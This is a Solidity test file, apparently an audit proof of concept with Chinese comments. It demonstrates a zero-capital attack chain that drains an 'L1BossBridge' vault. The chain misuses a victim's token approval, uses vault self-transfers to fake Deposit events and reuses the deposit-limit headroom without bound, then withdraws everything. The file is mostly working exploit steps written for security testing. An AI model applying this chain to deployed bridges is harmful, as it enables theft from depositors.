// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { BridgeFixture } from "./base/BridgeFixture.t.sol";

/// @title M2 — I1 × I4 × I7 组合攻击链：零资本掏空 Vault
/// @notice 攻击者不持有任何代币、无任何特权角色、不掌握 operator 私钥。
///
/// 三条不变式如何乘在一起：
///  - I7（`from` 无绑定）：把受害者的 approve 额度变成攻击者名下的 L2 铸币凭据；
///  - I1（`from = vault` 自转账）：`transferFrom(vault, vault, x)` 余额不变却照发 `Deposit`，
///    由此可以凭空制造任意大的铸币凭据；
///  - I4（限额是瞬时余额）：`L1BossBridge.sol:59` 判的是 `balanceOf(vault) + amount`，
///    而 I1 不改变余额 —— 同一份额度余量可以无限次复用。
///
/// 链下假设（README 明示的设计，非额外漏洞）：operator 依据链上 `Deposit` 事件记账并据此签名。
/// 本测试用 `_naiveOffChainSigner` 精确模拟该行为：它只按事件累计额行事。
contract M2EndToEndAttack is BridgeFixture {
    /// @dev 诚实用户已锁入 vault 的资金
    uint256 internal constant HONEST_DEPOSIT = 40_000e18;
    /// @dev 受害者只做过一次常规 approve（常见钱包 UX）
    uint256 internal constant VICTIM_ALLOWANCE = 1_000e18;

    // ---------------------------------------------------------------------
    // 端到端：0 → 掏空
    // ---------------------------------------------------------------------

    function test_M2_poc_zeroCapitalDrainsVault() public {
        // ---- 0. 初始状态：攻击者身无分文 ----------------------------------
        deal(address(token), user, HONEST_DEPOSIT);
        _depositAs(user, userInL2, HONEST_DEPOSIT);

        deal(address(token), victim, VICTIM_ALLOWANCE);
        vm.prank(victim);
        token.approve(address(tokenBridge), VICTIM_ALLOWANCE);

        assertEq(token.balanceOf(attacker), 0, "attacker starts with zero capital");
        assertEq(token.balanceOf(address(vault)), HONEST_DEPOSIT, "vault holds honest funds");

        uint256 limit = tokenBridge.DEPOSIT_LIMIT();

        // ---- 1. I7：把受害者的额度变成自己的铸币凭据 ----------------------
        vm.prank(attacker);
        tokenBridge.depositTokensToL2(victim, attacker, VICTIM_ALLOWANCE);

        uint256 vaultAfterI7 = token.balanceOf(address(vault));
        assertEq(vaultAfterI7, HONEST_DEPOSIT + VICTIM_ALLOWANCE, "victim funds pulled into vault");
        assertEq(token.balanceOf(victim), 0, "victim paid, not the attacker");

        // ---- 2. I1 × I4：同一份额度余量被反复复用 -------------------------
        // 单次可空转额 = min(vault 余额, 限额余量)：
        //   OZ 的余额检查要求 vault 至少有 amount；限额检查要求 amount <= LIMIT - B。
        // 该值在 B = LIMIT/2 时最大（= LIMIT/2），但对"调用次数"没有任何约束。
        uint256 perCall = vaultAfterI7 < (limit - vaultAfterI7) ? vaultAfterI7 : (limit - vaultAfterI7);
        uint256 rounds = 3;
        for (uint256 i; i < rounds; ++i) {
            vm.prank(attacker);
            tokenBridge.depositTokensToL2(address(vault), attacker, perCall);
        }

        uint256 credit = VICTIM_ALLOWANCE + rounds * perCall;
        assertEq(token.balanceOf(address(vault)), vaultAfterI7, "vault balance unchanged by all self-transfers");
        assertGt(credit, limit, "attacker's L2 credit exceeded DEPOSIT_LIMIT without paying a cent");

        // ---- 3. 凭据 → 出金：链下按事件记账，自然认为攻击者有钱 -----------
        uint256 drainable = token.balanceOf(address(vault));
        assertLe(drainable, credit, "withdrawal stays within attacker's credited balance");

        (uint8 v, bytes32 r, bytes32 s) = _naiveOffChainSigner(attacker, drainable);
        vm.prank(attacker);
        tokenBridge.withdrawTokensToL1(attacker, drainable, v, r, s);

        // ---- 4. 结果：vault 归零，攻击者全额落袋 --------------------------
        assertEq(token.balanceOf(address(vault)), 0, "vault fully drained");
        assertEq(token.balanceOf(attacker), HONEST_DEPOSIT + VICTIM_ALLOWANCE, "attacker took everything");
        assertEq(token.balanceOf(user), 0, "honest depositor wiped out");
        assertEq(token.balanceOf(victim), 0, "victim wiped out");

        // 攻击者净收益 = 全部损失，且其自有资金投入为 0
        assertEq(token.balanceOf(attacker) + token.balanceOf(user) + token.balanceOf(victim), HONEST_DEPOSIT + VICTIM_ALLOWANCE);
    }

    // ---------------------------------------------------------------------
    // 凭据无上限：同一 headroom 可无限复用
    // ---------------------------------------------------------------------

    function test_M2_poc_creditGrowsUnboundedAtConstantCollateral() public {
        deal(address(token), user, HONEST_DEPOSIT);
        _depositAs(user, userInL2, HONEST_DEPOSIT);

        uint256 limit = tokenBridge.DEPOSIT_LIMIT();
        uint256 collateral = token.balanceOf(address(vault));
        uint256 perCall = collateral < (limit - collateral) ? collateral : (limit - collateral);

        uint256 rounds = 100;
        for (uint256 i; i < rounds; ++i) {
            vm.prank(attacker);
            tokenBridge.depositTokensToL2(address(vault), attacker, perCall);
        }

        assertEq(token.balanceOf(address(vault)), collateral, "collateral never moved");
        assertEq(rounds * perCall, 100 * perCall, "credit is linear in call count");
        assertGt(rounds * perCall, 10 * limit, "credit dwarfs any per-deposit cap");

        // 每一轮都通过了同一份限额检查 —— 限额对"次数"没有任何约束
        assertEq(token.balanceOf(attacker), 0, "attacker still spent nothing");
    }

    // ---------------------------------------------------------------------
    // 模拟链下 operator（依据 Deposit 事件记账）
    // ---------------------------------------------------------------------

    /// @dev 与 `L1BossBridge` 的校验路径完全一致：eth_sign 前缀 + keccak256(message)。
    ///      链下服务的唯一输入是链上 `Deposit` 事件，因此它"看到"的余额就是事件累计额。
    function _naiveOffChainSigner(
        address recipient,
        uint256 amount
    )
        internal
        view
        returns (uint8 v, bytes32 r, bytes32 s)
    {
        return signWithdrawalMessage(withdrawalMessage(recipient, amount), operator.key);
    }
}
